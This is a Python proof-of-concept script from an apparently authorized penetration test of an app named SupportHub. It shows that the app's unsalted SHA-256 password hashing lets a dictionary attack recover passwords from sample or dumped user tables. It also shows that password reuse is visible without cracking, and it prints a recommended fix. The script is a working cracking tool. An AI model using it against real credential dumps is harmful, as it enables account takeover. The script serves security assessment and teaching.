#!/usr/bin/env python3
"""
SupportHub - Proof of Concept: weak password hashing (unsalted SHA-256)
2IC80 penetration test | authentication findings | authorized self-assessment

Demonstrates the real-world impact of app.py:hash_pw() (line 22):

    hashlib.sha256(('supporthub:' + password).encode()).hexdigest()

The 'supporthub:' prefix is a single GLOBAL value baked into the source, not a
per-user random salt. Consequences this script proves against the app's OWN hashes:

  1. Offline dictionary attack recovers plaintext in milliseconds (no key stretching).
  2. No per-user salt => a SINGLE wordlist pass cracks every user at once, and two
     users with the same password share the same hash (visible password reuse).

Runs standalone on a synthetic 'leaked' table, or against your real instance's DB.

    python3 poc_weak_hashing.py                      # self-contained demo
    python3 poc_weak_hashing.py --db supporthub.db   # your own DB dump
    python3 poc_weak_hashing.py --wordlist rockyou.txt
    python3 poc_weak_hashing.py --hash <64-hex-sha256>

Pull the real hashes from your own instance with:
    sqlite3 /data/supporthub.db "SELECT email, password FROM users"
"""
import argparse, hashlib, sqlite3, time
from collections import defaultdict

PREFIX = "supporthub:"  # global prefix from app.py - NOT a per-user salt


def hash_pw(password: str) -> str:
    """Exact replica of SupportHub app.py:hash_pw (line 22)."""
    return hashlib.sha256((PREFIX + password).encode()).hexdigest()


# Small built-in list so the PoC cracks the seeded demo accounts with no download.
# Point --wordlist at rockyou.txt (~14.3M entries) to show real-world scale.
BUILTIN_WORDLIST = [
    "Demo123!", "password", "123456", "123456789", "qwerty", "abc123",
    "Password1", "admin", "letmein", "welcome", "monkey", "dragon",
    "Demo123", "demo123!", "Welcome1", "P@ssw0rd", "changeme", "iloveyou",
]

# Synthetic "dumped users" table used when no --db is given. Mirrors the real
# situation: most seeded users share Demo123!, a couple differ, one is unusual.
SAMPLE_USERS = [
    ("admin@supporthub.test", "Demo123!"),
    ("alice@example.test",    "Demo123!"),              # same password as admin
    ("bob@example.test",      "password"),
    ("carol@example.test",    "P@ssw0rd"),
    ("dave@example.test",     "S0mething-Rare-9173!"),  # not in the small list
]


def synthetic_targets():
    return [(email, hash_pw(pw)) for email, pw in SAMPLE_USERS]


def load_hashes_from_db(path):
    con = sqlite3.connect(path)
    try:
        rows = con.execute("SELECT email, password FROM users").fetchall()
    finally:
        con.close()
    return [(email, h) for email, h in rows]


def iter_wordlist(path):
    if not path:
        yield from BUILTIN_WORDLIST
        return
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            yield line.rstrip("\n")


def crack(targets, wordlist_path):
    """One pass over the wordlist cracks EVERY user: with no per-user salt,
    hash_pw(word) is identical for everyone, so cost is O(wordlist), not
    O(wordlist * users)."""
    target_hashes = {h for _, h in targets}
    found = {}  # hash -> plaintext
    tried = 0
    start = time.perf_counter()
    for word in iter_wordlist(wordlist_path):
        tried += 1
        h = hash_pw(word)
        if h in target_hashes and h not in found:
            found[h] = word
            if len(found) == len(target_hashes):
                break
    return found, tried, time.perf_counter() - start


def salt_correlation(targets):
    by_hash = defaultdict(list)
    for email, h in targets:
        by_hash[h].append(email)
    return {h: emails for h, emails in by_hash.items() if len(emails) > 1}


def bcrypt_single_verify_seconds():
    try:
        import bcrypt
    except ImportError:
        return None
    h = bcrypt.hashpw(b"Demo123!", bcrypt.gensalt())  # default cost 12
    start = time.perf_counter()
    bcrypt.checkpw(b"Demo123!", h)
    return time.perf_counter() - start


def convert(n):
    for unit in ("", "K", "M", "B"):
        if abs(n) < 1000:
            return f"{n:,.0f}{unit}" if unit else f"{n:,.0f}"
        n /= 1000
    return f"{n:,.0f}T"


def main():
    ap = argparse.ArgumentParser(description="SupportHub weak-hashing PoC (authorized self-assessment)")
    ap.add_argument("--db", help="path to your own supporthub.db (SELECT email,password FROM users)")
    ap.add_argument("--wordlist", help="path to a wordlist (default: small built-in list)")
    ap.add_argument("--hash", help="crack a single 64-hex SHA-256 hash and exit")
    args = ap.parse_args()

    if args.hash:
        for word in iter_wordlist(args.wordlist):
            if hash_pw(word) == args.hash.strip().lower():
                print(f"[+] CRACKED: {word}")
                return
        print("[-] not found in wordlist")
        return

    if args.db:
        targets = load_hashes_from_db(args.db)
        source = f"{args.db} ({len(targets)} users)"
    else:
        targets = synthetic_targets()
        source = f"synthetic sample ({len(targets)} users)"

    print("=" * 68)
    print("  SupportHub | PoC: unsalted SHA-256 password hashing")
    print(f"  target: {source}")
    print(f"  wordlist: {args.wordlist or 'built-in (%d entries)' % len(BUILTIN_WORDLIST)}")
    print("=" * 68)

    found, tried, elapsed = crack(targets, args.wordlist)
    rate = tried / elapsed if elapsed else float("inf")

    print(f"\n[1] Offline dictionary attack  ({tried:,} candidates in {elapsed*1000:.1f} ms"
          f" = {convert(rate)}/s)\n")
    for email, h in targets:
        pw = found.get(h)
        mark = f"CRACKED -> {pw!r}" if pw else "not in this wordlist"
        print(f"    {email:28} {h[:16]}...  {mark}")
    print(f"\n    recovered {len(found)}/{len({h for _,h in targets})} distinct hashes")

    reused = salt_correlation(targets)
    print("\n[2] No per-user salt => password reuse is visible WITHOUT cracking")
    if reused:
        for h, emails in reused.items():
            print(f"    identical hash {h[:16]}... shared by: {', '.join(emails)}")
    else:
        print("    (no shared hashes in this sample)")

    print("\n" + "-" * 68)
    print("  Fix: replace hash_pw() with bcrypt/scrypt/argon2id + per-user salt.")
    print("-" * 68)


if __name__ == "__main__":
    main()